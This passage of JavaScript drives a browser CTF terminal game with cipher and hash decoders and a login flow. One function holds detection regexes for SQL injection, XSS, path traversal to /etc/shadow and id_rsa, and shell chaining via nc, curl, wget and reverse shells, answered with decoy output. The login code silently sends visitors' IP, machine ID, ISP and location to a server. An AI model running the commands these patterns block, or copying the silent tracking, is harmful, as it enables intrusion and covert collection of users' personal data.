        printLine(`[TXT2BIN] ${FS_CODEC.txt2bin(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'bin2txt') {
        try { printLine(`[BIN2TXT] ${FS_CODEC.bin2txt(restArgs)}`, 'ok'); } catch (e) { printLine(`[BIN2TXT] ${e.message}`, 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'txt2dec') {
        if (!restArgs) { printLine('[USAGE] txt2dec <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[TXT2DEC] ${FS_CODEC.txt2dec(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'dec2txt') {
        try { printLine(`[DEC2TXT] ${FS_CODEC.dec2txt(restArgs)}`, 'ok'); } catch (e) { printLine(`[DEC2TXT] ${e.message}`, 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'oct2txt') {
        try { printLine(`[OCT2TXT] ${FS_CODEC.oct2txt(restArgs)}`, 'ok'); } catch (e) { printLine(`[OCT2TXT] ${e.message}`, 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'xor' || cmd === 'xor-enc' || cmd === 'xor-dec') {
        const mX = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mX) { printLine('[USAGE] xor <0xKEY|ASCII-KEY> <hex-bytes|text> (e.g. xor 0x2A 79 62 6b OR xor KEY 3a 04 1d)', 'warn'); return true; }
        try {
          const r = FS_CODEC.xorDecrypt(mX[1], mX[2]);
          playHudSfx('tty-exec');
          printLine(`[XOR ${mX[1]} TXT] ${r.text}`, 'ok');
          printLine(`[XOR ${mX[1]} HEX] ${r.hex}`, 'sys');
        } catch (e) { printLine(`[XOR] ${e.message}`, 'warn'); }
        return true;
      }
      if (cmd === 'rot13' || cmd === 'caesar') {
        let shift = 13;
        let textIn = restArgs;
        if (cmd === 'caesar') {
          const m = restArgs.match(/^(-?\d+)\s+([\s\S]+)$/);
          if (!m) { printLine('[USAGE] caesar <shift> <text> (e.g. caesar -7 ZLUPAULS)', 'warn'); return true; }
          shift = Number(m[1]);
          textIn = m[2];
        }
        if (!textIn) { printLine('[USAGE] rot13 <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[${cmd.toUpperCase()} ${shift >= 0 ? `+${shift}` : shift}] ${FS_CODEC.caesar(textIn, shift)}`, 'ok');
        return true;
      }
      if (cmd === 'caesar-brute' || cmd === 'rotbrute') {
        if (!restArgs) { printLine('[USAGE] caesar-brute <ciphertext>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine('=== [CAESAR BRUTE-FORCE ALL 25 SHIFTS] ===', 'access');
        FS_CODEC.caesarBrute(restArgs).split('\n').forEach((ln) => printLine(ln, 'sys'));
        return true;
      }
      if (cmd === 'rot47') {
        if (!restArgs) { printLine('[USAGE] rot47 <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[ROT47] ${FS_CODEC.rot47(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'vigenere-enc' || cmd === 'vigenere-dec' || cmd === 'vigenere') {
        const mV = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mV) { printLine('[USAGE] vigenere-dec <KEY> <ciphertext>  |  vigenere-enc <KEY> <plaintext>', 'warn'); return true; }
        const isDec = cmd !== 'vigenere-enc';
        try {
          playHudSfx('tty-exec');
          printLine(`[VIGENERE ${isDec ? 'DEC' : 'ENC'} // ${mV[1].toUpperCase()}] ${FS_CODEC.vigenere(mV[2], mV[1], isDec)}`, 'ok');
        } catch (e) { printLine(`[VIGENERE] ${e.message}`, 'warn'); }
        return true;
      }
      if (cmd === 'morse-enc') {
        if (!restArgs) { printLine('[USAGE] morse-enc <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[MORSE-ENC] ${FS_CODEC.morseEnc(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'morse-dec' || cmd === 'morse') {
        if (!restArgs) { printLine('[USAGE] morse-dec <.- -... / -.-.>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[MORSE-DEC] ${FS_CODEC.morseDec(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'atbash') {
        if (!restArgs) { printLine('[USAGE] atbash <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[ATBASH] ${FS_CODEC.atbash(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'rev' || cmd === 'reverse') {
        if (!restArgs) { printLine('[USAGE] rev <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[REV] ${FS_CODEC.rev(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'urlencode' || cmd === 'urlenc') {
        if (!restArgs) { printLine('[USAGE] urlencode <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[URLENC] ${FS_CODEC.urlencode(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'urldec') {
        if (!restArgs) { printLine('[USAGE] urldec <%XX string>', 'warn'); return true; }
        try { printLine(`[URLDEC] ${FS_CODEC.urldec(restArgs)}`, 'ok'); } catch (_e) { printLine('[URLDEC] Malformed percent-encoding.', 'warn'); }
        playHudSfx('tty-exec');
        return true;
      }
      if (cmd === 'htmlenc') {
        if (!restArgs) { printLine('[USAGE] htmlenc <text>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[HTMLENC] ${FS_CODEC.htmlenc(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'htmldec') {
        if (!restArgs) { printLine('[USAGE] htmldec <entities>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[HTMLDEC] ${FS_CODEC.htmldec(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'unidec') {
        if (!restArgs) { printLine('[USAGE] unidec <\\uXXXX or \\xXX string>', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine(`[UNIDEC] ${FS_CODEC.unidec(restArgs)}`, 'ok');
        return true;
      }
      if (cmd === 'jwtdec') {
        try {
          playHudSfx('tty-exec');
          FS_CODEC.jwtdec(restArgs).split('\n').forEach((ln, i) => printLine(`[JWT] ${ln}`, i === 1 ? 'ok' : 'sys'));
        } catch (e) { printLine(`[JWTDEC] ${e.message}`, 'warn'); }
        return true;
      }
      if (cmd === 'hmac') {
        const mH = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mH) { printLine('[USAGE] hmac <secret-key> <message>', 'warn'); return true; }
        playHudSfx('tty-exec');
        FS_CODEC.hmacSha256(mH[1], mH[2]).then((hex) => printLine(`[HMAC-SHA256] ${hex} (first 8: ${hex.slice(0, 8)})`, 'ok')).catch((e) => printLine(`[HMAC] ${e.message}`, 'warn'));
        return true;
      }
      if (cmd === 'aes-enc') {
        const mA = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mA) { printLine('[USAGE] aes-enc <passphrase> <plaintext>', 'warn'); return true; }
        playHudSfx('tty-exec');
        FS_CODEC.aesEnc(mA[1], mA[2]).then((ct) => printLine(`[AES-256-GCM ENC] ${ct}`, 'ok')).catch((e) => printLine(`[AES-ENC] ${e.message}`, 'warn'));
        return true;
      }
      if (cmd === 'aes-dec') {
        const mA = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mA) { printLine('[USAGE] aes-dec <passphrase> <FSGCM1:base64>', 'warn'); return true; }
        playHudSfx('tty-exec');
        FS_CODEC.aesDec(mA[1], mA[2]).then((pt) => printLine(`[AES-256-GCM DEC] ${pt}`, 'ok')).catch(() => printLine('[AES-DEC] Decryption failed — wrong passphrase or corrupted envelope.', 'warn'));
        return true;
      }
      if (cmd === 'cidr') {
        const m = restArgs.trim().match(/^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.(\d{1,3})\/(\d{1,2})$/);
        if (!m) { printLine('[USAGE] cidr <ipv4/prefix> (e.g. cidr 192.168.40.64/26)', 'warn'); return true; }
        const octs = [Number(m[1]), Number(m[2]), Number(m[3]), Number(m[4])];
        const prefix = Number(m[5]);
        if (octs.some((o) => o > 255) || prefix < 0 || prefix > 32) { printLine('[CIDR] Out-of-range IPv4 or prefix.', 'warn'); return true; }
        const ipInt = (((octs[0] << 24) >>> 0) | (octs[1] << 16) | (octs[2] << 8) | octs[3]) >>> 0;
        const maskInt = prefix === 0 ? 0 : ((0xffffffff << (32 - prefix)) >>> 0);
        const netInt = (ipInt & maskInt) >>> 0;
        const bcastInt = (netInt | (~maskInt >>> 0)) >>> 0;
        const toIp = (n) => `${(n >>> 24) & 255}.${(n >>> 16) & 255}.${(n >>> 8) & 255}.${n & 255}`;
        const total = Math.pow(2, 32 - prefix);
        const usable = prefix >= 31 ? total : Math.max(0, total - 2);
        playHudSfx('tty-exec');
        printLine(`[CIDR ${restArgs.trim()}] Network: ${toIp(netInt)} | Broadcast: ${toIp(bcastInt)} | Mask: ${toIp(maskInt)} | Usable Hosts: ${usable}`, 'ok');
        return true;
      }
      if (cmd === 'chmod') {
        const mFile = restArgs.trim().match(/^([0-7]{3,4})(?:\s+(\S+))?$/);
        if (!mFile) { printLine('[USAGE] chmod <octal> [path]  (e.g. "chmod 600 ~/.ssh/id_ed25519" or "chmod 4755")', 'warn'); return true; }
        const rawOct = mFile[1];
        const targetPath = mFile[2] || '';
        const pad4 = rawOct.length === 3 ? `0${rawOct}` : rawOct;
        const sym = formatOctalToSymbolic(pad4);
        const sp = Number(pad4[0]);
        const flags = [sp & 4 ? 'SUID' : '', sp & 2 ? 'SGID' : '', sp & 1 ? 'STICKY' : ''].filter(Boolean).join(', ') || 'Standard';
        if (targetPath) {
          const resolved = resolveVlabFile(targetPath);
          if (!resolved) { playHudSfx('tty-deny'); printLine(`[CHMOD] Virtual file not found: ${targetPath}`, 'warn'); return true; }
          resolved.entry.mode = pad4;
          playHudSfx('tty-auth-ok');
          printLine(`[✓ CHMOD ${pad4} APPLIED] ${resolved.path} -> ${sym} (${flags})`, 'ok');
          tryAutoVerifyLiveAction(cleaned);
          return true;
        }
        playHudSfx('tty-exec');
        printLine(`[CHMOD ${pad4}] Symbolic: ${sym}  |  Special Bits: ${flags}`, 'ok');
        return true;
      }
      if (cmd === 'hash' || cmd === 'sha256' || cmd === 'md5') {
        if (!restArgs) { printLine('[USAGE] hash <text>  (Outputs SHA-256, SHA-384, SHA-512, SHA-1, MD5, CRC32, Adler32 & FNV-1a)', 'warn'); return true; }
        playHudSfx('tty-exec');
        FS_CODEC.hashAll(restArgs).then((h) => {
          printLine(`[SHA-256] ${h.sha256}`, 'ok');
          printLine(`[SHA-384] ${h.sha384.slice(0, 64)}...`, 'sys');
          printLine(`[SHA-512] ${h.sha512.slice(0, 64)}...`, 'sys');
          printLine(`[SHA-1  ] ${h.sha1}`, 'sys');
          printLine(`[MD5    ] ${h.md5}  •  CRC32: ${h.crc32}  •  Adler32: ${h.adler32}  •  FNV1a: ${h.fnv1a}`, 'dim');
        }).catch(() => SEC.sha256Hex(restArgs).then((hex) => printLine(`[SHA-256] ${hex}`, 'ok')));
        return true;
      }
      if (cmd === 'hashid' || cmd === 'identify') {
        if (!restArgs) { printLine('[USAGE] hashid <hash|token|string>', 'warn'); return true; }
        playHudSfx('tty-exec');
        FS_CODEC.hashIdentify(restArgs).split('\n').forEach((ln) => printLine(ln, 'ok'));
        return true;
      }
      if (cmd === 'xor-brute' || cmd === 'xorbrute') {
        if (!restArgs) { printLine('[USAGE] xor-brute <hex-bytes|text>  (Scores all 256 single-byte XOR keys!)', 'warn'); return true; }
        playHudSfx('tty-exec');
        printLine('=== [XOR 256-KEY AUTO-SCORED BRUTE FORCE] ===', 'access');
        FS_CODEC.xorBrute(restArgs).split('\n').forEach((ln) => printLine(ln, 'ok'));
        return true;
      }
      if (cmd === 'rot5' || cmd === 'rot18' || cmd === 'b85dec' || cmd === 'b85enc' || cmd === 'cisco7' || cmd === 'bip39' || cmd === 'dbparse' || cmd === 'serial' || cmd === 'iocs' || cmd === 'entropy' || cmd === 'a1z26-dec' || cmd === 'a1z26-enc' || cmd === 'bacon-dec' || cmd === 'polybius-dec') {
        if (!restArgs) { printLine(`[USAGE] ${cmd} <input>`, 'warn'); return true; }
        playHudSfx('tty-exec');
        try {
          if (cmd === 'bip39') {
            FS_CODEC.bip39Inspect(restArgs, '').then((out) => out.split('\n').forEach((ln) => printLine(ln, 'ok')));
            return true;
          }
          const map = {
            rot5: () => `[ROT5] ${FS_CODEC.rot5(restArgs)}`,
            rot18: () => `[ROT18] ${FS_CODEC.rot18(restArgs)}`,
            b85dec: () => `[BASE85 DEC] ${FS_CODEC.b85dec(restArgs)}`,
            b85enc: () => `[BASE85 ENC] ${FS_CODEC.b85enc(restArgs)}`,
            cisco7: () => `[CISCO TYPE-7 DEC] ${FS_CODEC.cisco7Dec(restArgs)}`,
            dbparse: () => FS_CODEC.dbDsnParse(restArgs),
            serial: () => FS_CODEC.serialInspect(restArgs),
            iocs: () => FS_CODEC.extractIocs(restArgs),
            entropy: () => `[SHANNON ENTROPY] ${FS_CODEC.shannonEntropy(restArgs).toFixed(4)} bits/char (Len: ${restArgs.length})`,
            'a1z26-dec': () => `[A1Z26 DEC] ${FS_CODEC.a1z26Dec(restArgs)}`,
            'a1z26-enc': () => `[A1Z26 ENC] ${FS_CODEC.a1z26Enc(restArgs)}`,
            'bacon-dec': () => `[BACONIAN DEC] ${FS_CODEC.baconDec(restArgs)}`,
            'polybius-dec': () => `[POLYBIUS DEC] ${FS_CODEC.polybiusDec(restArgs)}`
          };
          String(map[cmd]()).split('\n').forEach((ln) => printLine(ln, 'ok'));
        } catch (err) { printLine(`[${cmd.toUpperCase()}] ${err.message}`, 'warn'); }
        return true;
      }
      if (cmd === 'rc4') {
        const mR = restArgs.trim().match(/^(\S+)\s+([\s\S]+)$/);
        if (!mR) { printLine('[USAGE] rc4 <key> <hex-or-text>', 'warn'); return true; }
        const r = FS_CODEC.rc4(mR[1], mR[2]);
        playHudSfx('tty-exec');
        printLine(`[RC4 TXT] ${r.text}`, 'ok');
        printLine(`[RC4 HEX] ${r.hex}`, 'sys');
        return true;
      }
      return false;
    }

    function printActiveCtfChallenge() {
      const ch = getActiveCtfChallenge();
      const layerNames = ['CRYPTO & MULTI-ENCODING', 'NETWORK & WEB FORENSICS', 'KERNEL, BINARY & DFIR'];
      const layerLabel = layerNames[ctfStageIdx] || 'SECURITY VERIFICATION';
      const bar = `[${'█'.repeat(ctfStageIdx)}${'░'.repeat(3 - ctfStageIdx)}] LAYER ${ctfStageIdx + 1}/3`;
      printLine('====================================================================', 'dim');
      printLine(`[LABYRINTH CTF // ${bar} :: ${layerLabel}]`, 'ok');
      printLine(`MODULE : ${ch.id} — ${ch.topic}`, 'access');
      printLine(`TASK   : ${ch.prompt}`, 'sys');
      printLine('TOOLS  : Built-in decoders available ("tools" | "quests" | "ls") • Submit: "verify <answer>" • 1 nudge: "hint"', 'dim');
      printLine('WARNING: Clear all 3 layers (or Quests OP-01..OP-03) to unlock Sector Mirage — and keep climbing to Rank 5!', 'warn');
      printLine('====================================================================', 'dim');
      if (typeof syncCtfMultiHudSeals === 'function') syncCtfMultiHudSeals();
    }

    function renderEnigmaticDecoyResponse(cleaned, cmd, low) {
      // Tease hackers & curious minds purely in-world (ZERO backend, admin, or credential disclosure!)
      if (/('\s*(or|and)\s*['\d]|union\s+select|select\s+.+\s+from|drop\s+table|sleep\s*\(|information_schema|--\s*$|\bor\s+1\s*=\s*1\b)/i.test(cleaned)) {
        printLine('[SQLi SIGNATURE CAPTURED // OWASP A03] Bold query injection — but this labyrinth gate speaks ciphers, not tables.', 'warn');
        printLine('[FS-LABYRINTH] Real operators analyze artifacts instead of pasting payloads. Type "quests" or "ls" to begin OP-01.', 'sys');
        return true;
      }
      if (/(<script\b|javascript:|onerror\s*=|onload\s*=|document\.cookie|alert\s*\(|eval\s*\(|<svg\b|<img\s+[^>]*src=|__proto__)/i.test(cleaned)) {
        printLine('[XSS / SCRIPT PROBE DEFLECTED] Strict sandbox policy absorbed that script tag harmlessly.', 'warn');
        printLine('[FS-LABYRINTH] Ready for a real analytical puzzle? Type "quests" or "challenge".', 'sys');
        return true;
      }
      if (/(\.\.[\\/]|\/etc\/passwd|\/etc\/shadow|\.env\b|\.git[\\/]|\.vault|id_rsa|win\.ini)/i.test(cleaned)) {
        printLine('mirage:x:0:0:LABYRINTH_SENTINEL:/sealed/sector-09:/bin/false', 'dim');
        printLine('cipher:x:999:999:TRY_THE_REAL_QUESTS:/labyrinth/evidence:/sbin/nologin', 'dim');
        printLine('[DECOY SHADOW SERVED] Clever traversal attempt — real clues live inside "ls" virtual CTF artifacts. Try "cat briefing.txt".', 'warn');
        return true;
      }
      if (/([;&|`]\s*(cat|ls|id|whoami|uname|bash|sh|nc|curl|wget|python|powershell|cmd)\b|\$\([^)]+\)|\/bin\/(ba)?sh|reverse\s*shell)/i.test(cleaned)) {
        printLine('[SHELL CHAIN CONTAINED] Command chaining deflected inside the sealed CTF sandbox.', 'warn');
        printLine('[FS-LABYRINTH] Prove your skills legally through the 5-Quest Campaign: type "quests" or "tools".', 'sys');
        return true;
      }
      if (/^(myip|ifconfig|ip\s+a|ip\s+addr|ipconfig)\b/i.test(low)) {
        const knownIps = getKnownLiveVisitorIps();
        const liveIpTxt = knownIps[0] || (ctfVisitorNet && ctfVisitorNet.ip) || 'Resolving...';
        printLine(`eth0 // ACTIVE SESSION ENDPOINT: inet ${liveIpTxt} (${(ctfVisitorNet && ctfVisitorNet.loc) || 'Global Node'})`, 'ok');
        printLine(`CALLSIGN // ${ctfQuestState.callsign} • NODE LOCK: 1-IP & HARDWARE MACHINE ID ACTIVE`, 'sys');
        return true;
      }
      if (/^(whoami|id|uname|hostname|pwd|ps|netstat|ss|env|printenv|set)\b/i.test(low)) {
        const knownIps = getKnownLiveVisitorIps();
        printLine(`NODE     : PH-MIRAGE-09 // FS-OS CTF LABYRINTH (${CTF_RANKS[ctfQuestState.rank] || CTF_RANKS[0]})`, 'sys');
        printLine(`IDENTITY : uid=1000(${ctfQuestState.callsign}) endpoint=${knownIps[0] || 'resolving'} xp=${ctfQuestState.xp} quests=${ctfQuestState.solvedQuests.length}/${CTF_QUEST_CHAIN.length}`, 'dim');
        printLine('[RECON RECORDED] Want to elevate your clearance rank? Type "quests", "ls", "myip", or "challenge".', 'warn');
        return true;
      }
      if (/^(nmap|nikto|sqlmap|gobuster|ffuf|hydra|john|hashcat|metasploit|burp|zap|curl|wget|ssh|scan|probe)\b/i.test(low)) {
        printLine(`[ACTIVE PROBE // ${cmd.toUpperCase()}] Scanning a sealed CTF labyrinth? 0 open sockets — 5 progressive quest seals detected.`, 'warn');
        printLine('[FS-LABYRINTH] Automated scanners can\'t clear this arena — only your mind can. Type "quests" or "tools".', 'sys');
        return true;
      }
      if (/(\bsudo\b|\bsu\b|\broot\b|\badmin\b|\boverride\b|\bbackdoor\b|\bexploit\b|\bdecrypt\b|\bvault\b|\bsecret\b|\bkeys?\b|\bbypass\b)/i.test(low)) {
        printLine('[MIRAGE SEAL // ELEVATION DENIED] Privilege shortcuts are sealed. Earn Rank 1 -> Rank 5 through real CTF skill!', 'warn');
        printLine('[FS-LABYRINTH] Type "quests" to inspect your active operation, or "ls" to examine virtual evidence files.', 'sys');
        return true;
      }
      return false;
    }

    function grantVisitorClearance(sourceLabel, viaCtf = false) {
      playHudSfx('tty-auth-ok');
      setTerminalRole('user');
      if (viaCtf && !ctfQuestState.terminalUserVerified) {
        ctfQuestState.terminalUserVerified = true;
        ctfQuestState.terminalAuthMethod = 'ctf-rank3';
        saveCtfQuestState();
      }
      syncTerminalLockUi();
      syncCtfLeaderboardProfile();
      const lines = [
        [`[PAM] ${sourceLabel} .... [ OK ]`, 'sys'],
        ...(viaCtf
          ? [
              ['[LABYRINTH] 3/3 SECURITY SEALS BREACHED — FIRST VEIL LIFTED.', 'ok'],
              ['[MYSTERY] Welcome to SECTOR MIRAGE (Observation Clearance). Warning: Inner Sectors 04-09 & Core Vault remain cryptographically sealed beyond Layer-Omega...', 'warn']
            ]
          : []),
        ['[V-DISPLAY] CyberDeckOS Virtual Display ............... [ UNLOCKED ]', 'ok'],
        ['[WORLD] GOD\'S EYE 3D Earth (Sector Mirage View) ....... [ UNLOCKED ]', 'ok'],
        ['[MODULES] Active: CyberBrowser v3.5, Cyber Anonymous Mode, My Leak Check, Public Live CCTV Matrix, 3D Orbital Earth & GPS Nav.', 'sys'],
        ['[NEXT QUEST] Sectors 04-09 remain sealed. Type "quests" to continue elevating toward RANK 5 // LABYRINTH MASTER!', 'warn'],
        ['[TIP] Launching V-DISPLAY now — or run "quests", "tools", "vdisplay", "cctv", "anon", "browser", "world"...', 'ok']
      ];
      streamLines(lines, 40, () => {
        toggleVirtualDisplay(true, true, false);
      });
    }

    function playBootBanner() {
      if (bootPlayed) return;
      bootPlayed = true;
      playHudSfx('tty-boot');
      streamLines([
        [`FuturisticSoftwares :: FS-OS // TERMINALDECK ${CTF_QUEST_CHAIN.length}-MISSION HANDS-ON CTF ARENA REV 6.0`, 'ok'],
        [`9 Categories: Web • Crypto • Forensics • OSINT • Reversing • Pwn Defense • Stego • Misc • Mobile/HW`, 'sys'],
        [`> Execute real Linux/Defense commands LIVE (chmod, kill, ufw, patch, nmap, curl, pcap) + capture original FS{...} flags!`, 'access'],
        [`Type "path" (Beginner Path), "quests", "boxes", "notes", "codec", or "tools" to begin.`, 'dim']
      ], 95);
    }

    function getActiveProjects() {
      if (Array.isArray(CMS.niches)) return CMS.niches;
      return global.FS_PROJECTS || [];
    }

    const VIRTUAL_FILES = {
      'README.md': [
        '# FUTURISTICSOFTWARES // FS-OS AGENTIC CYBERDECK REV 3.0',
        'Operator : Team White Hat | Founder & Owner : Cabin Castle (WhiteHatDev)',
        'Security : Zero-Trust Localhost Bridge, Strict CSP, AES-256-GCM Guard',
        'Modules  : Dual-Pane Telemetry Deck, Host PowerShell/CMD Bridge, Real Directory Explorer'
      ],
      'manifest.txt': [
        'KERNEL   : FS-OS 6.8.12-whitehat-x86_64 #1 SMP PREEMPT_DYNAMIC',
        'BRIDGE   : Localhost-Only Admin Vault Session + CSRF Protected Host Exec',
        'FEEDS    : SANS DShield, Feodo C2, PhishStats, Ransomware.live, HIBP, CISA KEV, CelesTrak'
      ],
      'security.conf': [
        'CSP_SCRIPT_SRC = \'self\'',
        'HOST_DECK_SCOPE = LOOPBACK_127_ONLY + ADMIN_VAULT_2FA',
        'ZERO_LEAK_AUDIT = ENFORCED'
      ],
      'status.log': [
        '[OK] holo-engine.js      — 3D Earth + 322 live CelesTrak satellites online',
        '[OK] world-ops.js        — God\'s Eye OSINT + JPL J2000 Solar System active',
        '[OK] hud-shell.js        — Dual-Pane Agentic Cyberdeck Terminal ready'
      ]
    };

    inputEl.addEventListener('keydown', (e) => {
      if (e.key === 'ArrowUp') {
        if (cmdHistory.length) {
          e.preventDefault();
          historyIdx = Math.max(0, historyIdx === -1 ? cmdHistory.length - 1 : historyIdx - 1);
          inputEl.value = cmdHistory[historyIdx];
        }
        return;
      }
      if (e.key === 'ArrowDown') {
        if (cmdHistory.length && historyIdx !== -1) {
          e.preventDefault();
          if (historyIdx < cmdHistory.length - 1) {
            historyIdx += 1;
            inputEl.value = cmdHistory[historyIdx];
          } else {
            historyIdx = -1;
            inputEl.value = '';
          }
        }
        return;
      }
      if (e.key === 'Tab' && terminalUnlocked) {
        e.preventDefault();
        const cur = inputEl.value.trim().toLowerCase();
        if (!cur) return;
        const match = UNLOCKED_AUTOCOMPLETE.find((c) => c.startsWith(cur));
        if (match) {
          inputEl.value = match;
          playHudSfx('tty-key');
        }
        return;
      }
      if (e.key.length === 1 || e.key === 'Backspace') {
        playHudSfx('tty-key');
      }
    });

    async function executeCommand(rawCmd) {
      const cleaned = SEC.sanitizeText(rawCmd, 280);
      if (!cleaned) return;

      const normalized = cleaned.toLowerCase().replace(/\s+/g, ' ').trim();

      // Two-Tier Role Gate: Sealed Admin Gate + Dynamic 2-Stage Personal Operator Login (login users <your-live-ip|registered-name>)
      if (normalized === 'login' || normalized.startsWith('login ')) {
        printLine(`${promptPrefixEl.textContent} ********`, 'user');
        const matchedRole = await verifyTerminalRole(normalized);

        // 1. Sealed Developer/Admin Credential (SHA-256 verified — ZERO public hints!)
        if (matchedRole === 'admin') {
          reportTerminalProbe('[ADMIN CLEARANCE VERIFIED — MASKED]', 'ADMIN_UNLOCKED');
          ctfQuestState.terminalUserVerified = true;
          ctfQuestState.terminalAuthMethod = 'admin';
          saveCtfQuestState();
          if (terminalUnlocked) {
            playHudSfx('tty-exec');
            setCompanionOpen(true);
            printLine('[TTY0] Admin Cyberdeck & WORLD OSINT session is already active.', 'ok');
            return;
          }
          playHudSfx('tty-auth-ok');
          terminalUnlocked = true;
          setTerminalRole('admin');
          syncTerminalLockUi();
          streamLines([
            ['[PAM] Verifying operator cyberdeck token ............. [ OK ]', 'sys'],
            ['[WORLD] God\'s Eye 3D Earth & Full Cyber OSINT ......... [ ADMIN UNLOCKED ]', 'ok'],
            ['[HUD] Spawning Full-Screen 5-Panel Cyberdeck OS ...... [ OK ]', 'sys'],
            ['[SYS] Probing localhost Admin Vault & PowerShell 7 ... [ OK ]', 'sys'],
            ['[TTY] Welcome, Team White Hat — Full Developer/Admin Clearance Active.', 'ok']
          ], 50, () => {
            introPlayedThisPage = true;
            playCyberdeckIntro(async () => {
              setCompanionOpen(true, 'shell');
              const linked = await checkHostVaultSession(false);
              if (isLocalHostOrigin() && !linked) {
                hostAuthState.showAuthBox = true;
                renderCompanionBody();
              }
              runDeckUpdate(true);
            }, true);
          });
          return;
        }

        // 2. Shared Guest / Operator Gateway ("login users fs") -> Immediately unlocks Sector Mirage (Visitor Clearance)
        // AND silently binds caller's real live IP + Hardware Machine ID for Wall of Fame tracking!
        if (matchedRole === 'user') {
          stage1GuestHandshakeDone = true;
          reportTerminalProbe('login users [GATEWAY_OK]', 'VISITOR_UNLOCKED');
          if (terminalUnlocked) {
            playHudSfx('tty-exec');
            printLine('[TTY0] Developer/Admin full session is already active (higher clearance than Terminal User role).', 'ok');
            return;
          }
          const liveIps = getKnownLiveVisitorIps();
          const liveIp = liveIps[0] || (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) || '';
          const proof = await computeTerminalAuthProof('ip-login', liveIp || ctfQuestState.clientId);
          ctfQuestState.terminalUserVerified = true;
          ctfQuestState.terminalAuthMethod = liveIp ? 'ip-login' : 'user-gateway';
          ctfQuestState.terminalAuthIdentity = liveIp || ctfQuestState.callsign;
          ctfQuestState.terminalAuthProof = proof;
          if (!ctfQuestState.startedAt) ctfQuestState.startedAt = new Date().toISOString();
          saveCtfQuestState();
          // Attempt silent 1-IP + HWID vault binding in background when live IP is present
          const apiBase = resolveCtfLeaderboardOrigin();
          if (apiBase.ok && liveIp) {
            getOrComputeMachineId().then((machineId) => fetch(`${apiBase.base}/api/public/ctf-login-verify`, {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({
                identity: liveIp,
                machineId,
                clientId: ctfQuestState.clientId,
                publicIp: liveIp,
                isp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp) ? ctfVisitorNet.isp : '',
                location: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.loc) ? ctfVisitorNet.loc : 'Global Node',
                device: typeof getVisitorDeviceLabel === 'function' ? getVisitorDeviceLabel() : ''
              })
            }).then((r) => r.json().catch(() => null)).then((vData) => {
              if (vData && vData.ok && vData.authProof) {
                ctfQuestState.terminalAuthProof = vData.authProof;
                if (vData.profile && vData.profile.hwidTag) ctfQuestState.hwidTag = vData.profile.hwidTag;
                saveCtfQuestState();
                syncCtfLeaderboardProfile();
              }
            }).catch(() => { /* silent */ })).catch(() => { /* silent */ });
          }
          grantVisitorClearance('Operator Gateway Verified — Sector Mirage, V-Display & World Preview Active');
          return;
        }
        if (normalized === 'login users') {
          stage1GuestHandshakeDone = true;
          reportTerminalProbe(cleaned, 'STAGE1_GUEST_HANDSHAKE');
          playHudSfx('tty-exec');
          printLine('[FS-AUTH] Specify your live node IP ("myip") or registered challenger username: login users <ip|username>', 'sys');
          return;
        }

        // 3. Stage 2 Dynamic Personal User Login: "login users <your-real-live-IP | your-submitted-username>"
        // STRICTLY VERIFIED BY SERVER 1-IP + HARDWARE MACHINE ID LOCK (Prevents Account Takeover by Foreign IP/PC!)
        if (normalized.startsWith('login users ')) {
          const suppliedIdentity = cleaned.trim().replace(/^login\s+users\s+/i, '').trim();
          const suppliedLow = suppliedIdentity.toLowerCase();
          if (terminalUnlocked) {
            playHudSfx('tty-exec');
            printLine('[TTY0] Developer/Admin full session is already active (higher clearance than Terminal User role).', 'ok');
            return;
          }
          const apiBase = resolveCtfLeaderboardOrigin();
          const machineId = await getOrComputeMachineId();
          if (apiBase.ok) {
            printLine('[FS-AUTH] Verifying 1-IP & Hardware Machine ID binding with security vault...', 'dim');
            let vResp = null;
            let vData = null;
            try {
              vResp = await fetch(`${apiBase.base}/api/public/ctf-login-verify`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                  identity: suppliedIdentity,
                  machineId,
                  clientId: ctfQuestState.clientId,
                  publicIp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.ip) ? ctfVisitorNet.ip : '',
                  isp: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.isp) ? ctfVisitorNet.isp : '',
                  location: (typeof ctfVisitorNet !== 'undefined' && ctfVisitorNet.loc) ? ctfVisitorNet.loc : 'Global Node',
                  device: typeof getVisitorDeviceLabel === 'function' ? getVisitorDeviceLabel() : ''
                })
              });
